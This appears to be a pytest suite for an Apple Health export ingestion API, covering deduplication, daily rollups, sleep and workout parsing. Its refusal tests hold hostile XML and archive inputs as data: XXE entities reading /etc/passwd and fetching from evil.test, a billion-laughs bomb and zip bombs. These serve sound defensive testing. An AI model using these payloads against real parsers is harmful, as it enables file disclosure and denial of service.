"""POST /api/ingest/xml with small, hand-written Apple Health exports."""

import io
import time
import zipfile
from collections.abc import Callable
from typing import Any

import pytest
from fastapi.testclient import TestClient

from app.enums import Source
from app.ingest import apple_xml
from app.models import DailyMetrics, HealthRecord, Workout
from tests.support.api import Api, check_error
from tests.support.apple import DTD, PHONE, WATCH, export, record, sleep, steps, zipped
from tests.support.store import Store

COUNTS = ("seen", "inserted", "updated", "duplicates", "skipped")


def counts(result: dict[str, Any]) -> tuple[int, ...]:
    return tuple(result[name] for name in COUNTS)


def value(store: Store, name: str, day: str = "2026-03-17") -> float | None:
    row = store.day(day)
    return getattr(row, name) if row else None


class TestImport:
    ITEMS = (
        steps(3000, "2026-03-17 08:00", "2026-03-17 08:30"),
        steps(4000, "2026-03-17 18:00", "2026-03-17 18:45"),
        record("ActiveEnergyBurned", 400, "kcal", "2026-03-17 08:00", "2026-03-17 08:30"),
        record("RestingHeartRate", 52, "count/min", "2026-03-17 07:00"),
        record("HeartRateVariabilitySDNN", 60, "ms", "2026-03-17 03:00"),
        record("BodyMass", 78.4, "kg", "2026-03-17 07:05"),
        sleep("2026-03-16 23:00", "2026-03-17 06:30"),
    )

    def test_first_import(self, api: Api, store: Store) -> None:
        result = api.import_xml(export(*self.ITEMS))
        assert (result["kind"], result["status"]) == ("xml", "completed")
        assert counts(result) == (7, 7, 0, 0, 0)
        assert value(store, "steps") == 7000
        assert value(store, "active_calories") == 400
        assert value(store, "resting_heart_rate") == 52
        assert value(store, "hrv") == 60
        assert value(store, "weight_kg") == 78.4
        assert value(store, "sleep_hours") == pytest.approx(7.5)
        assert {r.source for r in store.all(HealthRecord)} == {Source.APPLE_HEALTH}

    def test_importing_twice_changes_nothing(self, api: Api, store: Store) -> None:
        def snapshot() -> list[tuple[Any, ...]]:
            return [
                (d.date, d.steps, d.active_calories, d.hrv, d.sleep_hours, d.weight_kg)
                for d in store.all(DailyMetrics, order_by=DailyMetrics.date)
            ]

        api.import_xml(export(*self.ITEMS))
        before = snapshot()
        assert counts(api.import_xml(export(*self.ITEMS))) == (7, 0, 0, 7, 0)
        assert snapshot() == before
        assert store.count(HealthRecord) == 7

    def test_a_later_export_adds_only_what_is_new(self, api: Api, store: Store) -> None:
        api.import_xml(export(*self.ITEMS))
        extra = steps(500, "2026-03-17 21:00", "2026-03-17 21:10")
        assert counts(api.import_xml(export(*self.ITEMS, extra))) == (8, 1, 0, 7, 0)
        assert value(store, "steps") == 7500

    def test_the_same_record_exported_from_another_timezone(self, api: Api, store: Store) -> None:
        # Apple writes every time with the offset the phone has on the day of the export
        at_home = export(steps(3000, "2026-03-17 08:00", "2026-03-17 08:30"))
        abroad = at_home.replace(b"2026-03-17 08:00:00 +0530", b"2026-03-16 22:30:00 -0400")
        abroad = abroad.replace(b"2026-03-17 08:30:00 +0530", b"2026-03-16 23:00:00 -0400")
        assert abroad != at_home
        api.import_xml(at_home)
        assert counts(api.import_xml(abroad)) == (1, 0, 0, 1, 0)
        assert value(store, "steps") == 3000

    def test_a_record_repeated_in_one_file(self, api: Api, store: Store) -> None:
        one = steps(3000, "2026-03-17 08:00", "2026-03-17 08:30")
        assert counts(api.import_xml(export(one, one))) == (2, 1, 0, 1, 0)
        assert value(store, "steps") == 3000

    def test_same_time_different_value_is_a_different_record(self, api: Api, store: Store) -> None:
        # The XML hash covers the value: an export is a log, not a total that grows
        first = steps(300, "2026-03-17 08:00", "2026-03-17 08:30")
        second = steps(200, "2026-03-17 08:00", "2026-03-17 08:30")
        assert counts(api.import_xml(export(first, second))) == (2, 2, 0, 0, 0)
        assert value(store, "steps") == 500

    def test_zip(self, api: Api, store: Store) -> None:
        archive = zipped(
            {
                "apple_health_export/workout-routes/route.gpx": b"<gpx/>",
                "apple_health_export/export_cda.xml": b"<ClinicalDocument/>",
                "apple_health_export/export.xml": export(*self.ITEMS),
            }
        )
        assert api.import_xml(archive, "export.zip")["inserted"] == 7
        assert value(store, "steps") == 7000

    def test_a_zip_from_a_phone_in_another_language(self, api: Api, store: Store) -> None:
        files = {
            "apple_health_export/Exportieren.xml": export(*self.ITEMS),
            "apple_health_export/export_cda.xml": b"<ClinicalDocument/>",
            "apple_health_export/workout-routes/route.gpx": b"<gpx/>",
        }
        assert api.import_xml(zipped(files), "Export.zip")["inserted"] == 7

    def test_the_file_name_does_not_matter(self, api: Api) -> None:
        archive = zipped({"apple_health_export/export.xml": export(*self.ITEMS)})
        assert api.import_xml(archive, "download")["inserted"] == 7

    def test_types_we_do_not_use_are_not_stored(self, api: Api, store: Store) -> None:
        api.import_xml(export(record("Height", 180, "cm", "2026-03-17 08:00"), *self.ITEMS))
        assert store.count(HealthRecord) == 7

    def test_an_empty_export(self, api: Api, store: Store) -> None:
        assert counts(api.import_xml(export())) == (0, 0, 0, 0, 0)
        assert store.count(DailyMetrics) == 0

    def test_more_records_than_fit_in_one_batch(self, api: Api, store: Store) -> None:
        items = [
            steps(1, f"2026-03-{d:02} {h:02}:{m:02}", source=source)
            for d in range(1, 11)
            for h in range(24)
            for m in range(0, 60, 3)
            for source in (PHONE, WATCH)
        ]
        assert counts(api.import_xml(export(*items))) == (9600, 9600, 0, 0, 0)
        assert value(store, "steps", "2026-03-05") == 480  # 24 h x 20, from one source


class TestRollup:
    def test_phone_and_watch_on_the_same_walk(self, api: Api, store: Store) -> None:
        # Phone 3000 + 2000 = 5000, watch 2500 + 3500 = 6000: the larger source, not 11,000
        api.import_xml(
            export(
                steps(3000, "2026-03-17 08:00", "2026-03-17 08:30", PHONE),
                steps(2000, "2026-03-17 18:00", "2026-03-17 18:30", PHONE),
                steps(2500, "2026-03-17 08:01", "2026-03-17 08:29", WATCH),
                steps(3500, "2026-03-17 18:01", "2026-03-17 18:29", WATCH),
            )
        )
        assert value(store, "steps") == 6000

    def test_the_winner_is_chosen_per_day_and_metric(self, api: Api, store: Store) -> None:
        def energy(amount: int, day: str, source: str) -> str:
            return record("ActiveEnergyBurned", amount, "kcal", f"{day} 09:00", source=source)

        api.import_xml(
            export(
                steps(9000, "2026-03-16 08:00", source=PHONE),
                steps(100, "2026-03-16 08:00", source=WATCH),
                steps(200, "2026-03-17 08:00", source=PHONE),
                steps(7000, "2026-03-17 08:00", source=WATCH),
                energy(50, "2026-03-16", PHONE),
                energy(600, "2026-03-16", WATCH),
            )
        )
        assert value(store, "steps", "2026-03-16") == 9000
        assert value(store, "active_calories", "2026-03-16") == 600
        assert value(store, "steps", "2026-03-17") == 7000

    def test_heart_metrics_are_daily_means(self, api: Api, store: Store) -> None:
        api.import_xml(
            export(
                *(
                    record("HeartRateVariabilitySDNN", v, "ms", f"2026-03-17 0{h}:00")
                    for h, v in enumerate((40, 50, 90))
                ),
                record("RestingHeartRate", 50, "count/min", "2026-03-17 07:00"),
                record("RestingHeartRate", 54, "count/min", "2026-03-17 19:00"),
            )
        )
        assert value(store, "hrv") == pytest.approx(60)  # (40 + 50 + 90) / 3
        assert value(store, "resting_heart_rate") == pytest.approx(52)

    def test_weight_is_the_last_reading_of_the_day(self, api: Api, store: Store) -> None:
        api.import_xml(
            export(
                record("BodyMass", 79.0, "kg", "2026-03-17 21:00"),
                record("BodyMass", 78.0, "kg", "2026-03-17 07:00"),
            )
        )
        assert value(store, "weight_kg") == 79.0

    def test_units(self, api: Api, store: Store) -> None:
        api.import_xml(
            export(
                record("ActiveEnergyBurned", 2092, "kJ", "2026-03-17 08:00"),
                record("BodyMass", 172, "lb", "2026-03-17 07:00"),
            )
        )
        assert value(store, "active_calories") == pytest.approx(500, abs=0.1)  # 2092 / 4.184
        assert value(store, "weight_kg") == pytest.approx(78.02, abs=0.01)  # 172 x 0.45359

    def test_a_record_belongs_to_its_local_day(self, api: Api, store: Store) -> None:
        # 00:10 in Kolkata is still the day before in UTC
        api.import_xml(export(steps(10, "2026-03-17 00:10"), steps(20, "2026-03-17 23:50")))
        assert value(store, "steps", "2026-03-17") == 30
        assert store.count(DailyMetrics) == 1


class TestSleep:
    def test_stages_across_midnight_belong_to_the_wake_up_day(self, api: Api, store: Store) -> None:
        # The first stage ends before midnight, yet it is part of the night that ends on the 17th
        api.import_xml(
            export(
                sleep("2026-03-16 22:30", "2026-03-16 23:40", "AsleepCore"),
                sleep("2026-03-16 23:40", "2026-03-17 01:00", "AsleepDeep"),
                sleep("2026-03-17 01:00", "2026-03-17 02:30", "AsleepREM"),
                sleep("2026-03-17 02:30", "2026-03-17 06:00", "AsleepCore"),
            )
        )
        assert value(store, "sleep_hours", "2026-03-17") == pytest.approx(7.5)
        assert value(store, "sleep_hours", "2026-03-16") is None

    def test_overlaps_are_merged(self, api: Api, store: Store) -> None:
        # 23:00-03:00 and 02:00-06:00 overlap by an hour: 7 h, not 8
        api.import_xml(
            export(
                sleep("2026-03-16 23:00", "2026-03-17 03:00", "AsleepUnspecified"),
                sleep("2026-03-17 02:00", "2026-03-17 06:00", "AsleepUnspecified"),
                sleep("2026-03-17 04:00", "2026-03-17 05:00", "AsleepREM"),  # fully inside
            )
        )
        assert value(store, "sleep_hours") == pytest.approx(7)

    def test_in_bed_and_awake_are_not_sleep(self, api: Api, store: Store) -> None:
        # 23:00-07:00 in bed, 1 h awake in the middle: 6.5 h asleep
        api.import_xml(
            export(
                sleep("2026-03-16 22:45", "2026-03-17 07:15", "InBed", PHONE),
                sleep("2026-03-16 23:00", "2026-03-17 03:00"),
                sleep("2026-03-17 03:00", "2026-03-17 04:00", "Awake"),
                sleep("2026-03-17 04:00", "2026-03-17 06:30"),
            )
        )
        assert value(store, "sleep_hours") == pytest.approx(6.5)

    def test_in_bed_alone_is_not_a_night_of_zero(self, api: Api, store: Store) -> None:
        api.import_xml(export(sleep("2026-03-16 22:45", "2026-03-17 07:15", "InBed", PHONE)))
        assert value(store, "sleep_hours") is None

    def test_two_sources_are_not_added_up(self, api: Api, store: Store) -> None:
        api.import_xml(
            export(
                sleep("2026-03-16 23:00", "2026-03-17 07:00", source=WATCH),
                sleep("2026-03-16 23:30", "2026-03-17 06:30", "AsleepUnspecified", PHONE),
            )
        )
        assert value(store, "sleep_hours") == pytest.approx(8)

    @pytest.mark.parametrize(
        ("resumed", "on_the_16th", "on_the_17th"),
        [
            # Asleep 21:00-22:00, then again until 06:00
            pytest.param("2026-03-16 23:59", None, 1 + 6 + 1 / 60, id="1 h 59 min is one night"),
            pytest.param("2026-03-17 00:01", 1, 6 - 1 / 60, id="2 h 01 min is two"),
        ],
    )
    def test_gap_between_sessions(
        self, api: Api, store: Store, resumed: str, on_the_16th: float | None, on_the_17th: float
    ) -> None:
        api.import_xml(
            export(
                sleep("2026-03-16 21:00", "2026-03-16 22:00"),
                sleep(resumed, "2026-03-17 06:00"),
            )
        )
        assert value(store, "sleep_hours", "2026-03-16") == (
            None if on_the_16th is None else pytest.approx(on_the_16th)
        )
        assert value(store, "sleep_hours", "2026-03-17") == pytest.approx(on_the_17th)

    def test_a_nap_counts_on_its_own_day(self, api: Api, store: Store) -> None:
        # The night (7 h) and an afternoon nap (30 min) both end on the 17th; the evening nap on
        # the 16th ends more than two hours before bed, so it stays on the 16th
        api.import_xml(
            export(
                sleep("2026-03-16 19:00", "2026-03-16 19:30"),
                sleep("2026-03-16 23:00", "2026-03-17 06:00"),
                sleep("2026-03-17 14:00", "2026-03-17 14:30"),
            )
        )
        assert value(store, "sleep_hours", "2026-03-16") == pytest.approx(0.5)
        assert value(store, "sleep_hours", "2026-03-17") == pytest.approx(7.5)

    def test_a_night_split_over_two_imports(self, api: Api, store: Store) -> None:
        # Exported at half past midnight, and again in the morning
        before = sleep("2026-03-16 22:30", "2026-03-16 23:45")
        after = sleep("2026-03-16 23:50", "2026-03-17 06:20")
        api.import_xml(export(before))
        assert value(store, "sleep_hours", "2026-03-16") == pytest.approx(1.25)
        api.import_xml(export(before, after))
        assert value(store, "sleep_hours", "2026-03-17") == pytest.approx(7.75)  # 1.25 + 6.5
        assert value(store, "sleep_hours", "2026-03-16") is None

    def test_the_second_half_can_arrive_on_its_own(self, api: Api, store: Store) -> None:
        api.import_xml(export(sleep("2026-03-17 00:30", "2026-03-17 06:30")))
        assert value(store, "sleep_hours", "2026-03-17") == pytest.approx(6)
        api.import_xml(export(sleep("2026-03-16 23:00", "2026-03-17 00:10")))
        assert value(store, "sleep_hours", "2026-03-17") == pytest.approx(7 + 10 / 60)


class TestWorkouts:
    TIMES = (
        'creationDate="2026-03-17 07:31:00 +0530" startDate="2026-03-17 07:00:00 +0530" '
        'endDate="2026-03-17 07:30:00 +0530"'
    )

    def test_before_ios_16(self, api: Api, store: Store) -> None:
        item = (
            '<Workout workoutActivityType="HKWorkoutActivityTypeRunning" duration="30" '
            'durationUnit="min" totalDistance="3.1" totalDistanceUnit="mi" '
            f'totalEnergyBurned="320" totalEnergyBurnedUnit="kcal" sourceName="W" {self.TIMES}/>'
        )
        for _ in range(2):
            api.import_xml(export(item))
        (saved,) = store.all(Workout)
        assert saved.kind == "run"
        assert (saved.duration_min, saved.calories) == (30, 320)
        assert saved.distance_km == pytest.approx(4.99, abs=0.01)  # 3.1 x 1.609

    def test_since_ios_16(self, api: Api, store: Store) -> None:
        item = (
            '<Workout workoutActivityType="HKWorkoutActivityTypeCycling" duration="30.0" '
            f'durationUnit="min" sourceName="W" {self.TIMES}>'
            '<WorkoutStatistics type="HKQuantityTypeIdentifierActiveEnergyBurned" '
            f'{self.TIMES} sum="250" unit="kcal"/>'
            '<WorkoutStatistics type="HKQuantityTypeIdentifierDistanceCycling" '
            f'{self.TIMES} sum="12.5" unit="km"/></Workout>'
        )
        api.import_xml(export(item))
        (saved,) = store.all(Workout)
        assert (saved.kind, saved.duration_min) == ("cycle", 30)
        assert (saved.calories, saved.distance_km) == (250, 12.5)


GOOD = steps(3000, "2026-03-17 08:00", "2026-03-17 08:30")


@pytest.mark.parametrize(
    "bad",
    [
        pytest.param(steps("abc", "2026-03-17 09:00"), id="value is not a number"),
        pytest.param(steps("", "2026-03-17 09:00"), id="empty value"),
        pytest.param(steps("NaN", "2026-03-17 09:00"), id="NaN"),
        pytest.param(steps("inf", "2026-03-17 09:00"), id="infinite"),
        pytest.param(steps(-50, "2026-03-17 09:00"), id="negative"),
        pytest.param(steps(5, "2026-13-45 09:00"), id="impossible date"),
        pytest.param(steps(5, "2026-03-17 09:00", "2026-03-17 08:00"), id="ends before it starts"),
        pytest.param(
            '<Record type="HKQuantityTypeIdentifierStepCount" sourceName="W" unit="count" '
            'value="5"/>',
            id="no dates",
        ),
        pytest.param(
            '<Record type="HKQuantityTypeIdentifierStepCount" sourceName="W" unit="count" '
            'startDate="2026-03-17 09:00:00 +0530" endDate="2026-03-17 09:00:00 +0530"/>',
            id="no value",
        ),
        pytest.param(record("BodyMass", 78, "stone-ish", "2026-03-17 09:00"), id="unknown unit"),
    ],
)
def test_a_malformed_record_is_skipped_not_fatal(api: Api, store: Store, bad: str) -> None:
    result = api.import_xml(export(bad, GOOD))
    assert result["status"] == "completed"
    assert (result["inserted"], result["skipped"]) == (1, 1)
    assert value(store, "steps") == 3000
    api.today()  # nothing unreadable was stored
    api.get("/api/trends")


def many(count: int) -> list[str]:
    return [
        steps(1, f"2026-03-{1 + n // 1440:02} {n // 60 % 24:02}:{n % 60:02}") for n in range(count)
    ]


BILLION_LAUGHS = (
    '<!DOCTYPE lolz [<!ENTITY a "lol">'
    + "".join(f'<!ENTITY {chr(98 + n)} "{(f"&{chr(97 + n)};") * 10}">' for n in range(9))
    + "]>\n"
)


class Refusals:
    def refused(self, api: Api, store: Store, content: bytes, name: str = "export.xml") -> None:
        response = api.upload(content, name)
        assert 400 <= response.status_code < 500, response.text
        check_error(response, response.status_code)
        (batch,) = api.get("/api/ingest/batches")
        assert batch["status"] == "failed"
        assert batch["kind"] == "xml"
        assert batch["error"]
        assert batch["finished_at"]
        assert store.count(HealthRecord) == 0
        assert store.count(DailyMetrics) == 0
        assert store.count(Workout) == 0


class TestRefusedFiles(Refusals):
    def test_truncated_after_thousands_of_good_records(self, api: Api, store: Store) -> None:
        whole = export(*many(12_000))
        self.refused(api, store, whole[: len(whole) - 200])

    def test_broken_markup(self, api: Api, store: Store) -> None:
        self.refused(api, store, export(GOOD, "<Record", GOOD))

    @pytest.mark.parametrize(
        "content",
        [
            pytest.param(b"", id="empty"),
            pytest.param(b"steps,8000\n", id="csv"),
            pytest.param(b"\x89PNG\r\n\x1a\n" + b"\x00" * 64, id="png"),
            pytest.param(b'<?xml version="1.0"?><gpx><trk/></gpx>', id="another xml format"),
            pytest.param(b"PK\x03\x04 not really a zip", id="damaged zip"),
        ],
    )
    def test_not_an_export(self, api: Api, store: Store, content: bytes) -> None:
        self.refused(api, store, content)

    def test_a_zip_without_an_export(self, api: Api, store: Store) -> None:
        self.refused(api, store, zipped({"holiday/photo.jpg": b"jpeg"}), "export.zip")

    def test_a_zip_with_two_exports(self, api: Api, store: Store) -> None:
        both = zipped({"a/export.xml": export(GOOD), "b/export.xml": export(GOOD)})
        self.refused(api, store, both, "export.zip")

    def test_a_crash_keeps_the_details_to_itself(
        self, api: Api, store: Store, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        def broken(*args: object) -> None:
            raise RuntimeError("disk full at /var/lib/secret")

        monkeypatch.setattr("app.services.ingest.rebuild_all", broken)
        response = api.upload(export(GOOD))
        assert response.status_code == 500
        assert "secret" not in response.text
        (batch,) = api.get("/api/ingest/batches")
        assert batch["status"] == "failed"
        assert "secret" not in batch["error"]
        assert store.count(HealthRecord) == 0

    def test_a_truncated_zip(self, api: Api, store: Store) -> None:
        archive = zipped({"apple_health_export/export.xml": export(*many(500))})
        self.refused(api, store, archive[: len(archive) // 2], "export.zip")

    @pytest.mark.parametrize(
        "dtd",
        [
            pytest.param('<!DOCTYPE HealthData [<!ENTITY who "me">]>', id="internal entity"),
            pytest.param(
                '<!DOCTYPE HealthData [<!ENTITY f SYSTEM "file:///etc/passwd">]>', id="local file"
            ),
            pytest.param(
                '<!DOCTYPE HealthData [<!ENTITY % p SYSTEM "http://evil.test/x.dtd"> %p;]>',
                id="parameter entity",
            ),
            pytest.param(BILLION_LAUGHS, id="billion laughs"),
        ],
    )
    def test_entity_declarations(self, api: Api, store: Store, dtd: str) -> None:
        started = time.process_time()
        self.refused(api, store, export(GOOD, dtd=dtd))
        assert time.process_time() - started < 2

    def test_apples_own_dtd_is_fine(self, api: Api) -> None:
        assert "<!ELEMENT" in DTD
        assert api.import_xml(export(GOOD))["inserted"] == 1

    def test_a_good_import_after_a_failed_one(self, api: Api, store: Store) -> None:
        self.refused(api, store, export(GOOD, "<Record"))
        assert api.import_xml(export(GOOD))["inserted"] == 1
        assert [b["status"] for b in api.get("/api/ingest/batches")] == ["completed", "failed"]

    def test_a_failed_import_keeps_what_was_there(self, api: Api, store: Store) -> None:
        api.import_xml(export(GOOD))
        whole = export(*many(3_000))
        assert api.upload(whole[:-200]).status_code >= 400
        assert value(store, "steps") == 3000
        assert store.count(HealthRecord) == 1


class TestZipBombs:
    MEGABYTE = 1024 * 1024

    @pytest.fixture
    def small(self, make_client: Callable[..., TestClient]) -> Api:
        return Api(make_client(max_xml_upload_bytes=self.MEGABYTE))

    def test_unpacked_size_is_limited(self, small: Api, store: Store) -> None:
        bomb = export(GOOD, " " * (60 * self.MEGABYTE), GOOD)
        archive = zipped({"apple_health_export/export.xml": bomb})
        assert len(archive) < self.MEGABYTE / 4  # it passes the upload cap easily
        started = time.process_time()
        response = small.upload(archive, "export.zip")
        assert time.process_time() - started < 5
        check_error(response, 413)
        assert store.count(HealthRecord) == 0
        assert small.get("/api/ingest/batches")[0]["status"] == "failed"

    def test_a_header_that_lies_about_the_size(self, small: Api, store: Store) -> None:
        bomb = export(GOOD, " " * (20 * self.MEGABYTE), GOOD)
        archive = bytearray(zipped({"export.xml": bomb}))
        real, fake = (n.to_bytes(4, "little") for n in (len(bomb), 1000))
        assert archive.count(real) == 2  # local header and central directory
        archive = archive.replace(real, fake)
        with pytest.raises(zipfile.BadZipFile):
            zipfile.ZipFile(io.BytesIO(archive)).read("export.xml")
        response = small.upload(bytes(archive), "export.zip")
        assert 400 <= response.status_code < 500
        assert store.count(HealthRecord) == 0

    def test_a_zip_inside_a_zip(self, small: Api, store: Store) -> None:
        inner = zipped({"export.xml": export(GOOD)})
        response = small.upload(zipped({"export.zip": inner}), "export.zip")
        assert 400 <= response.status_code < 500
        assert store.count(HealthRecord) == 0

    def test_plain_xml_just_over_the_limit(self, small: Api, store: Store) -> None:
        # The request as a whole is allowed a little more, for the form around the file
        content = export(GOOD).ljust(self.MEGABYTE + 500)
        check_error(small.upload(content), 413)
        assert store.count(HealthRecord) == 0


def attribute_defaults(count: int, value: str) -> str:
    listed = " ".join(f'a{n} CDATA "{value}"' for n in range(count))
    return f"<!DOCTYPE HealthData [<!ATTLIST x {listed}>]>"


class TestOversizedRecords(Refusals):
    """Memory is freed after each record, so a single huge one must not get through."""

    def test_many_elements_in_one_wrapper(self, api: Api, store: Store) -> None:
        self.refused(api, store, export(GOOD, "<w>" + "<x/>" * 50_001 + "</w>"))

    @pytest.mark.parametrize(
        "dtd",
        [
            pytest.param(attribute_defaults(1, "A" * 100_000), id="one large default"),
            pytest.param(attribute_defaults(2_000, ""), id="thousands of empty defaults"),
        ],
    )
    def test_defaults_copied_onto_every_element(self, api: Api, store: Store, dtd: str) -> None:
        self.refused(api, store, export(GOOD, "<w>" + "<x/>" * 50 + "</w>", dtd=dtd))

    @pytest.mark.parametrize(
        "item",
        [
            pytest.param("<w>" + "A" * 300_000 + "</w>", id="text"),
            pytest.param(f'<w note="{"A" * 300_000}"/>', id="attribute"),
        ],
    )
    def test_one_enormous_value(
        self, api: Api, store: Store, monkeypatch: pytest.MonkeyPatch, item: str
    ) -> None:
        monkeypatch.setattr(apple_xml, "MAX_RECORD_BYTES", 200_000)
        self.refused(api, store, export(GOOD, item))

    def test_attribute_text_adds_up(
        self, api: Api, store: Store, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(apple_xml, "MAX_RECORD_ATTRIBUTES", 10_000)
        note = "A" * 100
        self.refused(api, store, export(GOOD, "<w>" + f'<x note="{note}"/>' * 101 + "</w>"))

    def test_the_limits_are_per_record_not_per_file(
        self, api: Api, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(apple_xml, "MAX_RECORD_ELEMENTS", 5)
        monkeypatch.setattr(apple_xml, "MAX_RECORD_ATTRIBUTES", 2_000)
        monkeypatch.setattr(apple_xml, "MAX_RECORD_BYTES", 100_000)
        assert api.import_xml(export(*many(2_000)))["inserted"] == 2_000

    def test_a_long_workout_with_ten_thousand_events(self, api: Api, store: Store) -> None:
        when = 'date="2026-03-17 07:10:00 +0530"'
        event = f'<WorkoutEvent type="HKWorkoutEventTypeSegment" {when} duration="1"/>'
        workout = (
            '<Workout workoutActivityType="HKWorkoutActivityTypeRunning" duration="240" '
            'durationUnit="min" sourceName="Watch" startDate="2026-03-17 06:00:00 +0530" '
            f'endDate="2026-03-17 10:00:00 +0530">{event * 10_000}</Workout>'
        )
        assert api.import_xml(export(workout, GOOD))["inserted"] == 2
        assert [w.duration_min for w in store.all(Workout)] == [240]
